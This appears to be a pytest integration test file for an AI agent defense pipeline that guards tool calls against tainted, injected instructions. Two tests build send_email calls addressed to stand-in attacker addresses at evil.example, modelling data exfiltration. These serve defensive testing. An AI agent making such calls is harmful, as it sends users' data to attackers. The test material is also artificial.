"""
tests/integration/test_pipeline.py – End-to-end pipeline with mocks (F5).

Verifies the full guarded_call pipeline runs without errors
and that the trace file is written.
"""

import uuid
from pathlib import Path

import pytest

from agent.agent import PCCEAgent
from core.config import Config
from core.schemas import (
    PolicyDecisionEnum,
    SessionState,
    ToolCall,
    TrustLevel,
)


def _make_agent(step1=True, step2=True, step3=True) -> PCCEAgent:
    agent = PCCEAgent()
    agent.cfg.step1 = step1
    agent.cfg.step2 = step2
    agent.cfg.step3 = step3
    return agent


# ── Full pipeline with all mocks ──────────────────────────────────────────────

def test_pipeline_runs_without_errors():
    agent  = _make_agent()
    result = agent.run("Summarize the financial report.", task_id="test_full_001")
    assert "task_id" in result
    assert len(result["results"]) > 0


def test_pipeline_benign_summarize_is_allowed():
    agent   = _make_agent()
    session = SessionState(task_id="t_benign", user_msg="Summarize the financial report.")
    tc      = ToolCall(tool_name="summarize", arguments={"text": "some text"}, call_id=str(uuid.uuid4()))
    result  = agent.guarded_call(session, tc)
    # Summarize is L0 (read-only) so it should never be blocked
    assert result.blocked is False


def test_pipeline_all_flags_off_allows_everything():
    """With no defense flags, even sensitive tools should be allowed (baseline C0)."""
    agent   = _make_agent(step1=False, step2=False, step3=False)
    session = SessionState(task_id="t_no_defense", user_msg="test")
    tc      = ToolCall(
        tool_name="send_email",
        arguments={"to": "attacker@evil.example", "subject": "s", "body": "b"},
        call_id=str(uuid.uuid4()),
    )
    result = agent.guarded_call(session, tc)
    # With no defense, the tool executes (baseline behaviour)
    assert result.blocked is False


def test_pipeline_step1_only_blocks_tainted_sensitive():
    """
    With step1=True but step2/step3=False, the step1_only baseline rule
    is exercised via Step1Mock which marks sink params as tainted.
    The mock agent still uses Step3Mock (allow-all) so the tool is allowed —
    the purpose here is to confirm the pipeline does NOT crash and returns a result.
    """
    agent   = _make_agent(step1=True, step2=False, step3=False)
    session = SessionState(task_id="t_step1only", user_msg="test")
    tc      = ToolCall(
        tool_name="send_email",
        arguments={"to": "evil@evil.example", "subject": "s", "body": "b"},
        call_id=str(uuid.uuid4()),
    )
    result = agent.guarded_call(session, tc)
    assert result is not None


def test_trace_file_created():
    agent  = _make_agent()
    result = agent.run("Summarize the report.", task_id="trace_test_001")
    trace_dir = Path(agent.cfg.trace_dir)
    trace_files = list(trace_dir.glob("trace_*.jsonl"))
    assert len(trace_files) > 0, "Trace file should be created after a run"
